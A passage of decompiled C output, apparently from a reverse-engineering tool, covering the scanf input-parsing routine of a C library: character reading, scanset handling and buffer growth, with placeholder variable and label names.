    local_6f0 = (undefined1 (*) [16])(CONCAT44(local_6f0._4_4_,uVar15) & 0xffffffff00000008);
    lVar51 = (long)(int)uVar14;
    pauVar23 = local_738;
    pauVar56 = local_708;
    local_6f8 = pauVar41;
    while( true ) {
      pauVar58 = pauVar56;
      if ((uVar21 != 0) && (pauVar23 == (undefined1 (*) [16])((long)*pauVar56 + *(long *)pauVar27)))
      {
        pauVar23 = (undefined1 (*) [16])(long)((int)lVar51 + -1);
        if ((long)pauVar56 < lVar51) {
          pauVar23 = pauVar56;
        }
        local_700 = (undefined1 (*) [16])((long)*pauVar23 + (long)*pauVar56);
        lVar28 = FUN_0043a6b0();
        if (lVar28 == 0) {
          pauVar58 = (undefined1 (*) [16])((long)*pauVar56 + 1);
          lVar28 = FUN_0043a6b0(*(long *)pauVar27,pauVar58);
          if (lVar28 == 0) goto LAB_00423cf0;
          pauVar23 = (undefined1 (*) [16])((long)*pauVar56 + lVar28);
          *(long *)pauVar27 = lVar28;
        }
        else {
          *(long *)pauVar27 = lVar28;
          pauVar23 = (undefined1 (*) [16])((long)*pauVar56 + lVar28);
          pauVar58 = local_700;
        }
      }
      pauVar56 = local_6d0;
      pauVar41 = local_6f8;
      pauVar57 = (undefined1 (*) [16])((long)*pauVar23 + 1);
      (*pauVar23)[0] = (byte)uVar47;
      if ((int)lVar51 + -1 < 1) break;
      pbVar43 = *(undefined **)((long)*pauVar46 + 8);
      if (pbVar43 < *(byte **)pauVar46[1]) {
        *(byte **)((long)*pauVar46 + 8) = pbVar43 + 1;
        uVar47 = (uint)*pbVar43;
      }
      else {
        uVar47 = FUN_0042e8ac(pauVar46);
        if (uVar47 == 0xffffffff) goto LAB_00423ce4;
      }
      pauVar59 = (undefined1 (*) [16])((long)*pauVar59 + 1);
      lVar51 = lVar51 + -1;
      pauVar23 = pauVar57;
      pauVar56 = pauVar58;
    }
    uVar15 = (uint)local_6f0;
    local_708 = pauVar58;
    if ((((ulong)local_6c0 & 0x2100) != 0) &&
       ((undefined1 (*) [16])((long)pauVar57 - *(long *)local_6d0) != pauVar58)) {
      local_6c0 = (undefined1 (*) [16])CONCAT44(local_6c0._4_4_,uVar47);
      local_6d0 = pauVar53;
      lVar51 = FUN_0043a6b0();
      pauVar53 = local_6d0;
      uVar47 = (uint)local_6c0;
      if (lVar51 != 0) {
        *(long *)pauVar56 = lVar51;
      }
    }
    local_6a8 = (undefined1 (*) [16])CONCAT44(local_6a8._4_4_,(int)local_6a8 + 1);
    local_6d0 = (undefined1 (*) [16])0x0;
    local_738 = pauVar57;
  }
  else {
    uVar15 = uVar14 - 1;
    if (uVar15 != 0) {
      do {
        pbVar43 = *(undefined **)((long)*pauVar46 + 8);
        if (pbVar43 < *(byte **)pauVar46[1]) {
          *(byte **)((long)*pauVar46 + 8) = pbVar43 + 1;
          uVar47 = (uint)*pbVar43;
        }
        else {
          uVar47 = FUN_0042e8ac(pauVar46);
          if (uVar47 == 0xffffffff) goto LAB_00423ce4;
        }
        pauVar59 = (undefined1 (*) [16])((long)*pauVar59 + 1);
        uVar15 = uVar15 - 1;
      } while (uVar15 != 0);
      uVar15 = 0;
    }
  }
  goto LAB_00420220;
joined_r0x00428c18:
  if (iVar16 == 0) goto LAB_00428ddc;
LAB_00428c1c:
  uVar26 = uVar26 + 0xf & 0xfffffffffffffff8;
  if (iVar16 == 1) goto LAB_00428ddc;
  uVar26 = uVar26 + 8;
  iVar16 = iVar16 + -2;
  goto joined_r0x00428c18;
LAB_00428ddc:
  local_640._8_8_ = *(undefined8 *)(*local_710 + 8);
  local_640._0_8_ = uVar26;
LAB_00428c40:
  if (bVar13) {
    local_630._12_4_ = (undefined4)((ulong)*(undefined8 *)(local_710[1] + 8) >> 0x20);
    local_630._8_4_ = iVar45;
    local_630._0_8_ = *(undefined8 *)local_710[1];
    iVar19 = iVar45;
  }
LAB_00428c50:
  if ((iVar19 < 0) && (iVar19 + 7 < 0 != SCARRY4(iVar19,7))) {
    plVar24 = (long *)(local_640._8_8_ + (long)iVar19);
  }
  else {
    plVar24 = (long *)local_640._0_8_;
    local_640._0_8_ = local_640._0_8_ + 0xf & 0xfffffffffffffff8;
  }
LAB_00425698:
  local_738 = (undefined1 (*) [16])*plVar24;
  pauVar59 = local_738;
  goto joined_r0x004256ac;
  while( true ) {
    plVar30 = plVar30 + 1;
    iVar16 = iVar16 + -2;
    if (iVar16 == 0) break;
LAB_00425624:
    plVar30 = (long *)((long)plVar30 + 0xfU & 0xfffffffffffffff8);
    if (iVar16 == 1) goto LAB_0042936c;
  }
  bVar34 = true;
LAB_00425644:
  if (bVar34) {
    local_640._0_8_ = plVar30;
    plVar24 = plVar30;
  }
  if (bVar13) {
    iVar19 = iVar45;
  }
LAB_00425654:
  if ((-1 < iVar19) || (iVar19 + 7 < 0 == SCARRY4(iVar19,7))) goto LAB_00429378;
  plVar24 = (long *)(local_640._8_8_ + (long)iVar19);
LAB_0042297c:
  plVar24 = (long *)*plVar24;
  local_6d0 = (undefined1 (*) [16])plVar24;
  if (plVar24 == (long *)0x0) goto switchD_0042044c_default;
  local_6f0 = (undefined1 (*) [16])CONCAT44(local_6f0._4_4_,uVar14);
  local_700 = (undefined1 (*) [16])CONCAT44(local_700._4_4_,uVar47);
  local_708 = pauVar53;
  local_6f8 = pauVar27;
  local_738 = (undefined1 (*) [16])FUN_00439ba0(100);
  *plVar24 = (long)local_738;
  if (local_738 == (undefined1 (*) [16])0x0) {
    uVar18 = (int)local_6a8;
    if (((ulong)local_6c0 & 0x2000) != 0) {
      uVar18 = 0xffffffff;
    }
    local_6a8 = (undefined1 (*) [16])CONCAT44(local_6a8._4_4_,uVar18);
    pauVar58 = local_6a0;
    pauVar57 = local_698;
    goto switchD_0042044c_default;
  }
  goto LAB_00421be8;
LAB_0042936c:
  plVar24 = plVar30;
  local_640._0_8_ = plVar24;
  if (!bVar13) goto LAB_00425654;
LAB_00429378:
  local_640._0_8_ = (long)plVar24 + 0xfU & 0xfffffffffffffff8;
  goto LAB_0042297c;
joined_r0x0042984c:
  if (iVar16 == 0) goto LAB_004298ec;
LAB_00429850:
  uVar26 = uVar26 + 0xf & 0xfffffffffffffff8;
  if (iVar16 == 1) goto LAB_004298ec;
  uVar26 = uVar26 + 8;
  iVar16 = iVar16 + -2;
  goto joined_r0x0042984c;
LAB_004298ec:
  local_640._8_8_ = *(undefined8 *)(*local_710 + 8);
  local_640._0_8_ = uVar26;
LAB_00429874:
  if (bVar13) {
    local_630._12_4_ = (undefined4)((ulong)*(undefined8 *)(local_710[1] + 8) >> 0x20);
    local_630._8_4_ = iVar45;
    local_630._0_8_ = *(undefined8 *)local_710[1];
    iVar19 = iVar45;
  }
LAB_00429884:
  if ((iVar19 < 0) && (iVar19 + 7 < 0 != SCARRY4(iVar19,7))) {
    plVar24 = (long *)(local_640._8_8_ + (long)iVar19);
  }
  else {
    plVar24 = (long *)local_640._0_8_;
    local_640._0_8_ = local_640._0_8_ + 0xf & 0xfffffffffffffff8;
  }
LAB_00425374:
  local_730 = (undefined1 (*) [16])*plVar24;
  pauVar59 = local_730;
joined_r0x004256ac:
  if (pauVar59 == (undefined1 (*) [16])0x0) goto switchD_0042044c_default;
  goto LAB_00421c4c;
  while( true ) {
    plVar30 = plVar30 + 1;
    iVar16 = iVar16 + -2;
    if (iVar16 == 0) break;
LAB_00425300:
    plVar30 = (long *)((long)plVar30 + 0xfU & 0xfffffffffffffff8);
    if (iVar16 == 1) goto LAB_00427c10;
  }
  bVar34 = true;
LAB_00425320:
  if (bVar34) {
    local_640._0_8_ = plVar30;
    plVar24 = plVar30;
  }
  if (bVar13) {
    iVar19 = iVar45;
  }
LAB_00425330:
  if ((-1 < iVar19) || (iVar19 + 7 < 0 == SCARRY4(iVar19,7))) goto LAB_00427c1c;
  plVar24 = (long *)(local_640._8_8_ + (long)iVar19);
LAB_00421b98:
  plVar24 = (long *)*plVar24;
  local_6d0 = (undefined1 (*) [16])plVar24;
  if (plVar24 == (long *)0x0) goto switchD_0042044c_default;
  local_6f0 = (undefined1 (*) [16])CONCAT44(local_6f0._4_4_,uVar14);
  local_700 = (undefined1 (*) [16])CONCAT44(local_700._4_4_,uVar47);
  local_708 = pauVar53;
  local_6f8 = pauVar27;
  local_730 = (undefined1 (*) [16])FUN_00439ba0(400);
  *plVar24 = (long)local_730;
  if (local_730 == (undefined1 (*) [16])0x0) {
    uVar18 = (int)local_6a8;
    if (((ulong)local_6c0 & 0x2000) != 0) {
      uVar18 = 0xffffffff;
    }
    local_6a8 = (undefined1 (*) [16])CONCAT44(local_6a8._4_4_,uVar18);
    pauVar58 = local_6a0;
    pauVar57 = local_698;
    goto switchD_0042044c_default;
  }
LAB_00421be8:
  pauVar27 = local_6f8;
  pauVar53 = local_708;
  uVar14 = (uint)local_6f0;
  if (local_718 == (ulong *)0x0) {
LAB_004237b4:
    puVar12 = puVar11 + -0x110;
    *(undefined8 *)(puVar11 + -0x108) = 0;
    *(undefined8 *)(puVar11 + -0x100) = 0;
    *(ulong **)(puVar11 + -0xf8) = local_718;
    uVar26 = 1;
    uVar25 = 0;
    local_718 = (ulong *)(puVar11 + -0x100);
  }
  else {
    uVar25 = *local_718;
    uVar26 = uVar25 + 1;
    puVar12 = puVar11;
    if (uVar25 == 0x20) goto LAB_004237b4;
  }
  puVar10 = local_718;
  *local_718 = uVar26;
  puVar10[uVar25 + 2] = (ulong)local_6d0;
  local_708 = (undefined1 (*) [16])0x64;
  puVar11 = puVar12;
  uVar47 = (uint)local_700;
LAB_00421c4c:
  local_6f8 = (undefined1 (*) [16])CONCAT44(local_6f8._4_4_,uVar47);
  local_6f0 = (undefined1 (*) [16])CONCAT44(local_6f0._4_4_,uVar14);
  bVar13 = *(byte *)((long)*pauVar27 + 1) == 0x5e;
  pauVar27 = (undefined1 (*) [16])((long)*pauVar27 + 2);
  if (!bVar13) {
    pauVar27 = pauVar41;
  }
  local_700 = pauVar53;
  uVar26 = FUN_0043bae0(&local_490,0x100,1);
  uVar25 = (ulong)local_6f0 & 0xffffffff;
  if ((uVar26 & 1) == 0) goto LAB_00424964;
  auVar61._0_12_ = ZEXT812(0);
  auVar61._12_4_ = 0;
  *local_490 = auVar61;
  local_490[1] = auVar61;
  local_490[2] = auVar61;
  local_490[3] = auVar61;
  local_490[4] = auVar61;
  local_490[5] = auVar61;
  local_490[6] = auVar61;
  local_490[7] = auVar61;
  local_490[8] = auVar61;
  local_490[9] = auVar61;
  local_490[10] = auVar61;
  local_490[0xb] = auVar61;
  local_490[0xc] = auVar61;
  local_490[0xd] = auVar61;
  local_490[0xe] = auVar61;
  local_490[0xf] = auVar61;
  bVar37 = (*pauVar27)[0];
  uVar26 = (ulong)bVar37;
  if (bVar37 == 0x5d || bVar37 == 0x2d) {
    pauVar27 = (undefined1 (*) [16])((long)*pauVar27 + 1);
    *(byte *)((long)*local_490 + uVar26) = 1;
    uVar26 = (ulong)(byte)(*pauVar27)[0];
  }
  pauVar58 = local_6a0;
  pauVar57 = local_698;
  if ((int)uVar26 == 0) goto switchD_0042044c_default;
LAB_00421d24:
  pauVar27 = (undefined1 (*) [16])((long)*pauVar27 + 1);
  if ((int)uVar26 != 0x5d) {
    for (; ((int)uVar26 == 0x2d && (bVar37 = (*pauVar27)[0], bVar37 != 0x5d && bVar37 != 0));
        pauVar27 = (undefined1 (*) [16])((long)*pauVar27 + 1)) {
      bVar1 = *(byte *)((long)pauVar27[-1] + 0xe);
      uVar42 = (ulong)bVar1;
      uVar14 = (uint)bVar37;
      if (uVar14 < bVar1) break;
      if (bVar1 < uVar14) goto LAB_00421d5c;
      uVar26 = (ulong)uVar14;
    }
    *(byte *)((long)*local_490 + uVar26) = 1;
    bVar37 = (*pauVar27)[0];
    goto LAB_00421d1c;
  }
  if (uVar21 != 0) {
    if ((uint)local_6f8 == -1) {
      *(int *)local_6b0[5] = local_6d4;
LAB_0042757c:
      pauVar58 = local_6a0;
      pauVar57 = local_698;
      if ((int)local_6a8 == 0) {
LAB_00427588:
        local_6a8 = (undefined1 (*) [16])CONCAT44(local_6a8._4_4_,0xffffffff);
        pauVar58 = local_6a0;
        pauVar57 = local_698;
      }
      goto switchD_0042044c_default;
    }
    pbVar43 = *(undefined **)((long)*pauVar46 + 8);
    if (pbVar43 < *(byte **)pauVar46[1]) {
      *(byte **)((long)*pauVar46 + 8) = pbVar43 + 1;
      uVar47 = (uint)*pbVar43;
      pauVar53 = local_700;
    }
    else {
      local_6f8 = local_700;
      uVar47 = FUN_0042e8ac(pauVar46);
      uVar25 = (ulong)local_6f0 & 0xffffffff;
      pauVar53 = local_6f8;
      if (uVar47 == 0xffffffff) goto LAB_0042757c;
    }
    pauVar57 = local_698;
    pauVar58 = local_6a0;
    local_770 = &local_5c0;
    auVar7._8_8_ = 0;
    auVar7._0_8_ = local_5c0._8_8_;
    local_5c0 = auVar7 << 0x40;
    if ((bool)*(byte *)((long)*local_490 + (long)(int)uVar47) != bVar13) {
      local_720 = &local_78;
      pauVar59 = (undefined1 (*) [16])((long)*pauVar23 + 1);
      uVar21 = 0;
      local_728 = (undefined1 (*) [16])
                  (CONCAT44(local_728._4_4_,(uint)local_6c0) & 0xffffffff00002100);
      pauVar56 = local_730;
      pauVar58 = local_708;
      local_700 = pauVar27;
      local_6f8 = pauVar23;
      local_6f0 = pauVar53;
      if (uVar48 == 0) goto LAB_00423574;
LAB_00423530:
      do {
        if ((-1 < (int)uVar25) &&
           (uVar14 = (int)uVar25 - 1, uVar25 = (ulong)uVar14, pauVar53 = local_6f0,
           pauVar23 = local_6f8, pauVar41 = local_700, (int)uVar14 < 1)) goto LAB_00424508;
        while( true ) {
          pbVar43 = *(undefined **)((long)*pauVar46 + 8);
          if (pbVar43 < *(byte **)pauVar46[1]) {
            *(byte **)((long)*pauVar46 + 8) = pbVar43 + 1;
            uVar47 = (uint)*pbVar43;
          }
          else {
            uVar47 = FUN_0042e8ac(pauVar46);
            if (uVar47 == 0xffffffff) {
              local_6d4 = *(int *)local_6b0[5];
              uVar47 = 0xffffffff;
              pauVar53 = local_6f0;
              pauVar23 = local_6f8;
              pauVar41 = local_700;
              goto LAB_00424508;
            }
          }
          pauVar23 = local_6f8;
          pauVar41 = local_700;
          if ((bool)*(byte *)((long)*local_490 + (long)(int)uVar47) == bVar13) {
            local_720 = local_6f0;
            local_6f0 = (undefined1 (*) [16])CONCAT44(local_6f0._4_4_,uVar47);
            local_730 = pauVar56;
            local_708 = pauVar58;
            FUN_0042f3ec(pauVar46,uVar47 & 0xff);
            pauVar53 = local_720;
            uVar47 = (uint)local_6f0;
            pauVar56 = local_730;
            pauVar58 = local_708;
            goto LAB_00424508;
          }
          pauVar59 = (undefined1 (*) [16])((long)*pauVar59 + 1);
          if (uVar54 != 0) goto LAB_00423530;
LAB_00423574:
          local_78[0] = (undefined1)uVar47;
          lVar51 = FUN_0043eb80(pauVar56,local_720,1,local_770);
          if (lVar51 != -2) break;
          uVar21 = uVar21 + 1;
          if (0xf < uVar21) {
            FUN_00460a80("cnt < MB_LEN_MAX","vfscanf-internal.c",0xb18,"__vfscanf_internal");
          }
        }
        pauVar56 = (undefined1 (*) [16])((long)*pauVar56 + 4);
        if ((uint)local_728 != 0) {
          lVar51 = (long)pauVar58 * 4;
          uVar21 = 0;
          if (pauVar56 == (undefined1 (*) [16])(*(long *)local_6d0 + (long)pauVar58 * 4)) {
            lVar28 = FUN_0043a6b0(*(long *)local_6d0,(long)pauVar58 << 3);
            if (lVar28 == 0) {
              lVar28 = FUN_0043a6b0(*(long *)local_6d0,lVar51 + 4);
              if (lVar28 == 0) {
                if (((uint)local_6c0 >> 0xd & 1) != 0) goto LAB_00427588;
                *(undefined4 *)(*(long *)local_6d0 + (long)((long)pauVar58[-1] + 0xf) * 4) = 0;
                local_6a8 = (undefined1 (*) [16])CONCAT44(local_6a8._4_4_,(int)local_6a8 + 1);
                local_6d0 = (undefined1 (*) [16])0x0;
                pauVar58 = local_6a0;
                pauVar57 = local_698;
                goto switchD_0042044c_default;
              }
              pauVar58 = (undefined1 (*) [16])((long)*pauVar58 + 1);
              *(long *)local_6d0 = lVar28;
              pauVar56 = (undefined1 (*) [16])(lVar28 + lVar51);
            }
            else {
              pauVar58 = (undefined1 (*) [16])((long)pauVar58 << 1);
              *(long *)local_6d0 = lVar28;
              pauVar56 = (undefined1 (*) [16])(lVar28 + lVar51);
            }
          }
          goto LAB_00423530;
        }
        uVar21 = 0;
      } while( true );
    }
    local_698 = pauVar46;
    FUN_0042f3ec(pauVar46,uVar47 & 0xff);
    pauVar46 = local_698;
    goto switchD_0042044c_default;
  }
  if ((uint)local_6f8 == -1) {
    *(int *)local_6b0[5] = local_6d4;
LAB_00429a40:
    pauVar58 = local_6a0;
    pauVar57 = local_698;
    if ((int)local_6a8 != 0) goto switchD_0042044c_default;
LAB_00424964:
    local_6a8 = (undefined1 (*) [16])CONCAT44(local_6a8._4_4_,0xffffffff);
    pauVar58 = local_6a0;
    pauVar57 = local_698;
    goto switchD_0042044c_default;
  }
  pbVar43 = *(undefined **)((long)*pauVar46 + 8);
  if (pbVar43 < *(byte **)pauVar46[1]) {
    *(byte **)((long)*pauVar46 + 8) = pbVar43 + 1;
    uVar47 = (uint)*pbVar43;
    pauVar53 = local_700;
  }
  else {
    local_6f8 = local_700;
    uVar47 = FUN_0042e8ac(pauVar46);
    uVar25 = (ulong)local_6f0 & 0xffffffff;
    pauVar53 = local_6f8;
    if (uVar47 == 0xffffffff) goto LAB_00429a40;
  }
  pauVar57 = local_698;
  pauVar58 = local_6a0;
  pauVar56 = local_6d0;
  if ((bool)*(byte *)((long)*local_490 + (long)(int)uVar47) == bVar13) {
    local_698 = pauVar46;
    FUN_0042f3ec(pauVar46,uVar47 & 0xff);
    pauVar46 = local_698;
    goto switchD_0042044c_default;
  }
  uVar14 = (uint)local_6c0;
  local_728 = (undefined1 (*) [16])(CONCAT44(local_728._4_4_,(uint)local_6c0) & 0xffffffff00002100);
  local_6f0 = (undefined1 (*) [16])(CONCAT44(local_6f0._4_4_,uVar18) & 0xffffffff00000001);
  pauVar58 = local_708;
  pauVar57 = local_738;
  pauVar59 = pauVar23;
  local_720 = pauVar27;
  local_700 = pauVar23;
  local_6f8 = pauVar53;
  do {
    pauVar59 = (undefined1 (*) [16])((long)*pauVar59 + 1);
    pauVar23 = pauVar58;
    pauVar53 = pauVar57;
    if (uVar29 == 0) {
      pauVar53 = (undefined1 (*) [16])((long)*pauVar57 + 1);
      (*pauVar57)[0] = (byte)uVar47;
      if (((uint)local_728 != 0) &&
         (lVar51 = *(long *)pauVar56, pauVar53 == (undefined1 (*) [16])((long)*pauVar58 + lVar51)))
      {
        pauVar23 = (undefined1 (*) [16])((long)pauVar58 << 1);
        local_708 = pauVar46;
        while (lVar51 = FUN_0043a6b0(lVar51,pauVar23), pauVar46 = local_708, lVar51 == 0) {
          pauVar53 = (undefined1 (*) [16])((long)*pauVar58 + 1);
          if (pauVar23 <= pauVar53) {
            if ((uVar14 >> 0xd & 1) != 0) goto LAB_00424964;
            *(byte *)((long)pauVar58[-1] + *(long *)local_6d0 + 0xf) = 0;
            local_6a8 = (undefined1 (*) [16])CONCAT44(local_6a8._4_4_,(int)local_6a8 + 1);
            local_6d0 = (undefined1 (*) [16])0x0;
            pauVar46 = local_708;
            pauVar58 = local_6a0;
            pauVar57 = local_698;
            goto switchD_0042044c_default;
          }
          lVar51 = *(long *)pauVar56;
          pauVar23 = pauVar53;
        }
        *(long *)pauVar56 = lVar51;
        pauVar53 = (undefined1 (*) [16])((long)*pauVar58 + lVar51);
      }
    }
    if ((-1 < (int)uVar25) && (uVar15 = (int)uVar25 - 1, uVar25 = (ulong)uVar15, uVar15 == 0)) {
      pauVar27 = local_700;
      pauVar41 = local_720;
      uVar15 = (uint)local_6f0;
      local_738 = pauVar53;
      local_708 = pauVar23;
      goto LAB_00424218;
    }
    pbVar43 = *(undefined **)((long)*pauVar46 + 8);
    if (pbVar43 < *(byte **)pauVar46[1]) {
      *(byte **)((long)*pauVar46 + 8) = pbVar43 + 1;
      uVar47 = (uint)*pbVar43;
    }
    else {
      uVar47 = FUN_0042e8ac(pauVar46);
      if (uVar47 == 0xffffffff) {
        local_6d4 = *(int *)local_6b0[5];
        uVar47 = 0xffffffff;
        pauVar27 = local_700;
        pauVar41 = local_720;
        uVar15 = (uint)local_6f0;
        local_738 = pauVar53;
        local_708 = pauVar23;
        goto LAB_00424218;
      }
    }
    pauVar27 = local_700;
    pauVar41 = local_720;
    pauVar58 = pauVar23;
    pauVar57 = pauVar53;
  } while ((bool)*(byte *)((long)*local_490 + (long)(int)uVar47) != bVar13);
  uVar15 = (uint)local_6f0;
  local_6f0 = (undefined1 (*) [16])CONCAT44(local_6f0._4_4_,uVar47);
  local_738 = pauVar53;
  local_708 = pauVar23;
  FUN_0042f3ec(pauVar46,uVar47 & 0xff);
  uVar47 = (uint)local_6f0;
LAB_00424218:
  pauVar23 = local_6d0;
  pauVar58 = local_6a0;
  pauVar57 = local_698;
  if (pauVar27 == pauVar59) goto switchD_0042044c_default;
  pauVar53 = local_6f8;
  if (uVar3 == 0) {
    pauVar27 = (undefined1 (*) [16])((long)*local_738 + 1);
    (*local_738)[0] = 0;
    if ((((ulong)local_6c0 & 0x2100) != 0) &&
       ((undefined1 (*) [16])((long)pauVar27 - *(long *)local_6d0) != local_708)) {
      local_6c0 = (undefined1 (*) [16])CONCAT44(local_6c0._4_4_,uVar47);
      local_6d0 = local_6f8;
      lVar51 = FUN_0043a6b0();
      pauVar53 = local_6d0;
      uVar47 = (uint)local_6c0;
      if (lVar51 != 0) {
        *(long *)pauVar23 = lVar51;
      }
    }
    uVar15 = 0;
    local_6a8 = (undefined1 (*) [16])CONCAT44(local_6a8._4_4_,(int)local_6a8 + 1);
    local_6d0 = (undefined1 (*) [16])0x0;
    local_738 = pauVar27;
  }
  goto LAB_00420220;
LAB_00427c10:
  plVar24 = plVar30;
  local_640._0_8_ = plVar24;
  if (!bVar13) goto LAB_00425330;
LAB_00427c1c:
  local_640._0_8_ = (long)plVar24 + 0xfU & 0xfffffffffffffff8;
  goto LAB_00421b98;
LAB_00421d5c:
  do {
    *(byte *)((long)*local_490 + uVar42) = 1;
    uVar42 = uVar42 + 1;
    bVar37 = (*pauVar27)[0];
  } while ((byte)uVar42 < bVar37);
LAB_00421d1c:
  uVar26 = (ulong)bVar37;
  if (bVar37 == 0) goto switchD_0042044c_default;
  goto LAB_00421d24;
LAB_00424508:
  local_708 = pauVar58;
  local_730 = pauVar56;
  pauVar58 = local_6a0;
  pauVar57 = local_698;
  if (uVar21 != 0) {
    *(undefined4 *)local_6b0[5] = 0x54;
    goto switchD_0042044c_default;
  }
  if (pauVar23 == pauVar59) goto switchD_0042044c_default;
  if (uVar4 != 0) goto LAB_0042191c;
  goto LAB_00424518;
LAB_00422fbc:
  uVar47 = iVar19 + 0x30;
  iVar19 = iVar16;
  if (local_498 == local_4a0) {
    pauVar27 = local_4a0;
    iVar45 = iVar16;
    if (local_498 == (undefined1 (*) [16])0x0) {
      local_740 = (undefined1 (*) [16])CONCAT44(local_740._4_4_,uVar14 - 1);
      if (uVar14 == 0) {
LAB_00425010:
        local_740 = (undefined1 (*) [16])CONCAT44(local_740._4_4_,uVar14);
        iVar19 = iVar16;
      }
    }
    else {
LAB_00423390:
      local_4a0 = pauVar27;
      pauVar23 = local_490;
      pauVar53 = local_498;
      local_728 = (undefined1 (*) [16])CONCAT44(local_728._4_4_,uVar47);
      local_6f0 = (undefined1 (*) [16])CONCAT44(local_6f0._4_4_,uVar14);
      uVar21 = FUN_0043ba20();
      uVar14 = (uint)local_6f0;
      bVar37 = (byte)local_728;
      if ((uVar21 & 1) == 0) {
        local_4a0 = (undefined1 (*) [16])0x0;
        local_498 = (undefined1 (*) [16])0x0;
      }
      else {
LAB_004233c0:
        local_498 = (undefined1 (*) [16])((long)*local_490 + local_488);
        local_4a0 = (undefined1 (*) [16])((long)local_490 + ((long)pauVar53 - (long)pauVar23) + 1);
        *(byte *)((long)local_490 + ((long)pauVar53 - (long)pauVar23)) = bVar37;
      }
LAB_00422ee8:
      local_740 = (undefined1 (*) [16])CONCAT44(local_740._4_4_,uVar14 - (0 < (int)uVar14));
      iVar19 = iVar16;
      iVar16 = iVar45;
LAB_00422efc:
      if (uVar47 == 0xffffffff) {
        *(int *)local_6b0[5] = local_6d4;
        pauVar53 = local_778;
        pauVar41 = local_780;
        uVar47 = 0xffffffff;
        uVar14 = (uint)local_740;
        goto LAB_00422f44;
      }
    }
  }
  else {
    pauVar53 = (undefined1 (*) [16])((long)*local_4a0 + 1);
    (*local_4a0)[0] = (byte)uVar47;
    local_4a0 = pauVar53;
    if (uVar14 == 0) {
      local_740 = (undefined1 (*) [16])((ulong)local_740._4_4_ << 0x20);
    }
    else {
      local_740 = (undefined1 (*) [16])CONCAT44(local_740._4_4_,uVar14 - 1);
    }
  }
LAB_00422ffc:
  pbVar43 = *(undefined **)((long)*pauVar46 + 8);
  if (pbVar43 < *(byte **)pauVar46[1]) {
    *(byte **)((long)*pauVar46 + 8) = pbVar43 + 1;
    uVar47 = (uint)*pbVar43;
  }
  else {
    uVar47 = FUN_0042e8ac(pauVar46);
    if (uVar47 == 0xffffffff) {
      local_6d4 = *(int *)local_6b0[5];
      pauVar53 = local_778;
      pauVar41 = local_780;
      uVar47 = 0xffffffff;
      uVar14 = (uint)local_740;
      goto LAB_00422f44;
    }
  }
  pauVar59 = (undefined1 (*) [16])((long)*pauVar59 + 1);
  if ((uint)local_740 == 0) goto LAB_00423024;
  goto LAB_00422b3c;
LAB_00423024:
  pauVar53 = local_778;
  pauVar41 = local_780;
  uVar14 = (uint)local_740;
  goto LAB_00422f44;
LAB_00422210:
  local_4a0 = (undefined1 (*) [16])0x0;
  local_498 = (undefined1 (*) [16])0x0;
  goto LAB_00421df8;
joined_r0x00427890:
  if (iVar16 == 0) goto LAB_004278dc;
LAB_00427894:
  uVar21 = uVar21 + 0xf & 0xfffffffffffffff8;
  if (iVar16 == 1) goto LAB_004278dc;
  uVar21 = uVar21 + 8;
  iVar16 = iVar16 + -2;
  goto joined_r0x00427890;
joined_r0x00425af0:
  if (iVar16 == 0) goto LAB_0042602c;
LAB_00425af4:
  uVar21 = uVar21 + 0xf & 0xfffffffffffffff8;
  if (iVar16 == 1) goto LAB_0042602c;
  uVar21 = uVar21 + 8;
  iVar16 = iVar16 + -2;
  goto joined_r0x00425af0;
joined_r0x00429f34:
  if (iVar16 == 0) goto LAB_00426020;
LAB_00429f38:
  uVar21 = uVar21 + 0xf & 0xfffffffffffffff8;
  local_640._8_8_ = *(undefined8 *)(*local_710 + 8);
  if (iVar16 == 1) goto LAB_00426020;
  uVar21 = uVar21 + 8;
  iVar16 = iVar16 + -2;
  local_640._8_8_ = uVar8;
  goto joined_r0x00429f34;
  while( true ) {
    plVar30 = plVar30 + 1;
    iVar16 = iVar16 + -2;
    if (iVar16 == 0) break;
LAB_0042245c:
    plVar30 = (long *)((long)plVar30 + 0xfU & 0xfffffffffffffff8);
    if (iVar16 == 1) goto LAB_004250b0;
  }
  bVar34 = true;
  goto LAB_0042247c;
  while( true ) {
    plVar30 = plVar30 + 1;
    iVar16 = iVar16 + -2;
    if (iVar16 == 0) break;
LAB_00425734:
    plVar30 = (long *)((long)plVar30 + 0xfU & 0xfffffffffffffff8);
    if (iVar16 == 1) goto LAB_004250b0;
  }
  bVar34 = true;
LAB_0042247c:
  if (bVar34) {
    local_640._0_8_ = plVar30;
    plVar24 = plVar30;
  }
  if (bVar13) {
    iVar19 = iVar45;
  }
LAB_0042248c:
  plVar30 = plVar24;
  if ((iVar19 < 0) && (iVar19 + 7 < 0 != SCARRY4(iVar19,7))) {
    plVar30 = (long *)(local_640._8_8_ + (long)iVar19);
  }
  else {
LAB_004250bc:
    local_640._0_8_ = (long)plVar30 + 0xfU & 0xfffffffffffffff8;
  }
LAB_00421838:
  *(undefined8 *)*plVar30 = uVar22;
LAB_00421840:
  local_6a8 = (undefined1 (*) [16])CONCAT44(local_6a8._4_4_,(int)local_6a8 + 1);
LAB_00421854:
  uVar15 = 0;
  pauVar53 = local_700;
  goto LAB_00420220;
LAB_004250b0:
  local_640._0_8_ = plVar30;
  plVar24 = plVar30;
  uVar47 = (uint)local_6f0;
  iVar19 = (int)uStack_6b8;
  if (!bVar13) goto LAB_0042248c;
  goto LAB_004250bc;
joined_r0x00425f30:
  if (iVar16 == 0) goto LAB_00426020;
LAB_00425f34:
  uVar21 = uVar21 + 0xf & 0xfffffffffffffff8;
  if (iVar16 == 1) goto LAB_00426020;
  uVar21 = uVar21 + 8;
  iVar16 = iVar16 + -2;
  goto joined_r0x00425f30;
LAB_00426020:
  uVar38 = (undefined1)uVar22;
  local_640._0_8_ = uVar21;
  uVar47 = (uint)local_6f0;
  iVar16 = local_630._8_4_;
  goto LAB_00425f58;
joined_r0x00425fec:
  if (iVar16 == 0) goto LAB_0042602c;
LAB_00425ff0:
  uVar21 = uVar21 + 0xf & 0xfffffffffffffff8;
  if (iVar16 == 1) goto LAB_0042602c;
  uVar21 = uVar21 + 8;
  iVar16 = iVar16 + -2;
  goto joined_r0x00425fec;
LAB_0042602c:
  uVar40 = (undefined4)uVar22;
  local_640._0_8_ = uVar21;
  uVar47 = (uint)local_6f0;
  iVar16 = local_630._8_4_;
  goto LAB_00425b18;
joined_r0x00423a18:
  if (iVar16 == 0) goto LAB_004278dc;
LAB_00423a1c:
  uVar21 = uVar21 + 0xf & 0xfffffffffffffff8;
  if (iVar16 == 1) goto LAB_004278dc;
  uVar21 = uVar21 + 8;
  iVar16 = iVar16 + -2;
  goto joined_r0x00423a18;
